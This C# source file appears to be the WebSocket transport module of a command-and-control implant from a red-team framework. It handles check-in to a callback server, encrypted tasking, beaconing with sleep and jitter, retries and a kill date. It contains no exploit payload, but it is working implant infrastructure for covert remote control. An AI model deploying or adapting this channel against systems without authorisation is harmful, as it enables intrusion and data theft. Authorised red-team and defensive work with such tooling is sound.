using Agent.Interfaces;
using Agent.Models;
using Agent.Utilities;
using System.Net.WebSockets;
using System.Text.Json;
using Websocket.Client;

namespace Agent.Profiles.Websocket
{
    public class Websocket : IProfile
    {
        public string Name => "websocket";
        private ILogger logger { get; set; }
        private IAgentConfig agentConfig { get; set; }
        private IMessageManager messageManager { get; set; }
        private ICryptoManager crypt { get; set; }
        private string url { get; set; }
        private string endpoint { get; set; }
        private string userAgent { get; set; }
        private string hostHeader { get; set; }
        public int connectAttempt { get; set; }    
        public int maxAttempts { get; set; }
        private IWebsocketClient _client { get; set; }
        private CancellationTokenSource cancellationTokenSource { get; set; } = new CancellationTokenSource();
        public bool HasBeaconFailed { get; private set; }
        public event EventHandler<TaskingReceivedArgs>? SetTaskingReceived;
        private const int CHECKIN_TIMEOUT_MS = 60000;
        private const int RETRY_DELAY_MS = 1000;
        private int checkinTimeoutMs = CHECKIN_TIMEOUT_MS;
        private int retryDelayMs = RETRY_DELAY_MS;
        private bool checkedIn = false;
        private int clientStarted = 0;
        private ManualResetEventSlim checkinAvailable = new ManualResetEventSlim(false);
        private CheckinResponse? cir;
        public Websocket(IAgentConfig config, ICryptoManager crypto, ILogger logger, IMessageManager messageManager)
            : this(config, crypto, logger, messageManager, WebsocketProfileConfig.Default)
        {
        }

        internal Websocket(IAgentConfig config, ICryptoManager crypto, ILogger logger, IMessageManager messageManager, WebsocketProfileConfig profileConfig)
        {
            ArgumentNullException.ThrowIfNull(profileConfig);

            this.agentConfig = config;
            this.crypt = crypto;
            this.logger = logger;
            this.messageManager = messageManager;
            this.endpoint = profileConfig.Endpoint;
            this.url = $"{profileConfig.CallbackHost.TrimEnd('/')}:{profileConfig.CallbackPort}/{this.endpoint}";
            this.userAgent = profileConfig.UserAgent;
            this.hostHeader = profileConfig.HostHeader;
            this.maxAttempts = 5;
            this.connectAttempt = 0;

            var factory = new Func<ClientWebSocket>(() =>
            {
                var client = new ClientWebSocket
                {
                    Options =
                    {
                        KeepAliveInterval = TimeSpan.FromSeconds(0),
                        // Proxy = ...
                        // ClientCertificates = ...
                    }
                };

                if (!String.IsNullOrEmpty(this.hostHeader))
                {
                    client.Options.SetRequestHeader("Host", this.hostHeader);
                }

                client.Options.SetRequestHeader("Accept-Type", "Push");

                return client;
            });


            this._client = new WebsocketClient(new Uri(this.url), factory)
            {
                ReconnectTimeout = null
            };
            SubscribeClientEvents();
        }

        internal Websocket(IAgentConfig config, ICryptoManager crypto, ILogger logger, IMessageManager messageManager, IWebsocketClient client, int maxAttempts = 5, int retryDelayMs = RETRY_DELAY_MS, int checkinTimeoutMs = CHECKIN_TIMEOUT_MS)
        {
            this.agentConfig = config;
            this.crypt = crypto;
            this.logger = logger;
            this.messageManager = messageManager;
            this.url = string.Empty;
            this.endpoint = string.Empty;
            this.userAgent = string.Empty;
            this.hostHeader = string.Empty;
            this.maxAttempts = maxAttempts;
            this.connectAttempt = 0;
            this.retryDelayMs = retryDelayMs;
            this.checkinTimeoutMs = checkinTimeoutMs;
            this._client = client;
            SubscribeClientEvents();
        }

        private void SubscribeClientEvents()
        {
            this._client.MessageReceived.Subscribe(msg =>
            {
                try
                {
                    if (string.IsNullOrEmpty(msg?.Text))
                    {
                        return;
                    }

                    WebSocketMessage? wm = JsonSerializer.Deserialize<WebSocketMessage>(msg.Text, WebsocketJsonContext.Default.WebSocketMessage);
                    if (wm is null || string.IsNullOrEmpty(wm.data))
                    {
                        return;
                    }

                    string decrypted = this.crypt.Decrypt(wm.data);
                    if (string.IsNullOrEmpty(decrypted))
                    {
                        return;
                    }

                    if (!checkedIn)
                    {
                        cir = JsonSerializer.Deserialize(decrypted, CheckinResponseJsonContext.Default.CheckinResponse);
                        checkinAvailable.Set();
                        return;
                    }

                    GetTaskingResponse? gtr = JsonSerializer.Deserialize(decrypted, GetTaskingResponseJsonContext.Default.GetTaskingResponse);
                    if (gtr is null)
                    {
                        return;
                    }
                    TaskingReceivedArgs tra = new TaskingReceivedArgs(gtr);

                    SetTaskingReceived?.Invoke(this, tra);
                }
                catch (Exception e)
                {
                    this.logger.Debug($"[ws] MessageReceived error: {e.Message}");
                }
            });


            this._client.ReconnectionHappened.Subscribe(info =>
            {
            });
            this._client.DisconnectionHappened.Subscribe(info => {
            
            });

        }
        private async Task EnsureStartedAsync()
        {
            if (Interlocked.CompareExchange(ref clientStarted, 1, 0) == 0)
            {
                try
                {
                    await this._client.Start();
                }
                catch
                {
                    // Allow a later retry instead of permanently latching "started".
                    Interlocked.Exchange(ref clientStarted, 0);
                    throw;
                }
            }
        }
        public async Task<CheckinResponse> Checkin(Checkin checkin)
        {
            this.checkedIn = false;
            this.checkinAvailable.Reset();
            this.connectAttempt = 0;
            try
            {
                await EnsureStartedAsync();
            }
            catch (Exception e)
            {
                this.logger.Debug($"[ws] Start failed: {e.Message}");
                return new CheckinResponse() { status = "failed" };
            }

            bool sent = false;
            do
            {
                if (await this.Send(JsonSerializer.Serialize(checkin, CheckinJsonContext.Default.Checkin)))
                {
                    sent = true;
                    break;
                }

                this.connectAttempt++;
                try
                {
                    await Task.Delay(this.retryDelayMs, cancellationTokenSource.Token);
                }
                catch (OperationCanceledException)
                {
                    break;
                }
            } while (this.connectAttempt < this.maxAttempts);

            if (!sent)
            {
                return new CheckinResponse() { status = "failed" };
            }

            try
            {
                if (!checkinAvailable.Wait(this.checkinTimeoutMs, cancellationTokenSource.Token) || this.cir is null)
                {
                    return new CheckinResponse() { status = "failed" };
                }
            }
            catch (OperationCanceledException)
            {
                return new CheckinResponse() { status = "failed" };
            }

            this.checkedIn = true;
            this.connectAttempt = 0;

            return this.cir;
        }
        public async Task StartBeacon()
        {
            this.HasBeaconFailed = false;
            this.connectAttempt = 0;
            // Compute before EnsureStartedAsync(): a reconnecting (non-running) client
            // must send the initial poll frame so the server re-associates our UUID.
            bool sendInitialPoll = !this.checkedIn || !this._client.IsRunning;
            this.checkedIn = true;
            this.cancellationTokenSource?.Dispose();
            this.cancellationTokenSource = new CancellationTokenSource();
            try
            {
                await EnsureStartedAsync();
            }
            catch (Exception e)
            {
                this.logger.Debug($"[ws] StartBeacon start failed: {e.Message}");
            }

            while (!cancellationTokenSource.Token.IsCancellationRequested)
            {
                if (this.agentConfig.killDate <= DateTime.Now)
                {
                    this.StopBeacon();
                    break;
                }

                if (this.messageManager.GetPendingOutboundPayload() is not null)
                {
                    try
                    {
                        await Task.Delay(this.retryDelayMs, cancellationTokenSource.Token);
                    }
                    catch (OperationCanceledException)
                    {
                        break;
                    }
                }
                else if (!sendInitialPoll && !this.messageManager.HasResponses())
                {
                    try
                    {
                        int sleepMs = Math.Max(100, Misc.GetSleep(this.agentConfig.sleep, this.agentConfig.jitter) * 1000);
                        await this.messageManager.WaitForResponsesAsync(TimeSpan.FromMilliseconds(sleepMs), cancellationTokenSource.Token);
                    }
                    catch (OperationCanceledException)
                    {
                        break;
                    }

                    if (!this.messageManager.HasResponses())
                    {
                        continue;
                    }
                }
                try
                {
                    sendInitialPoll = false;
                    string payload = this.messageManager.GetPendingOutboundPayload() ?? messageManager.GetAgentResponseString();
                    this.messageManager.SetPendingOutboundPayload(payload);
                    if (await this.Send(payload))
                    {
                        this.messageManager.SetPendingOutboundPayload(null);
                        this.connectAttempt = 0;
                    }
                    else
                    {
                        this.connectAttempt++;
                    }
                }
                catch (Exception e)
                {
                    this.logger.Debug($"[ws] Beacon error: {e.Message}");
                    this.connectAttempt++;
                }

                if (this.connectAttempt >= this.maxAttempts)
                {
                    this.HasBeaconFailed = true;
                    this.cancellationTokenSource.Cancel();
                    try
                    {
                        await this._client.Stop(WebSocketCloseStatus.EndpointUnavailable, "Exiting");
                    }
                    catch (Exception e)
                    {
                        this.logger.Debug($"[ws] Stop error: {e.Message}");
                    }
                    finally
                    {
                        // Keep the client undisposed and restartable so profile
                        // failover/switch-back can reuse this instance.
                        Interlocked.Exchange(ref clientStarted, 0);
                    }
                }
            }
        }
        public bool StopBeacon()
        {
            this.cancellationTokenSource.Cancel();
            return true;
        }
        private Task<bool> Send(string json)
        {
            try
            {
                if (!this._client.IsRunning)
                {
                    return Task.FromResult(false);
                }

                json = this.crypt.Encrypt(json);
                if (string.IsNullOrEmpty(json))
                {
                    return Task.FromResult(false);
                }

                WebSocketMessage m = new WebSocketMessage()
                {
                    client = true,
                    data = json,
                    tag = String.Empty
                };

                string message = JsonSerializer.Serialize(m, WebsocketJsonContext.Default.WebSocketMessage);

                this._client.Send(message);
                return Task.FromResult(true);
            }
            catch
            {
                return Task.FromResult(false);
            }
        }
    }
}
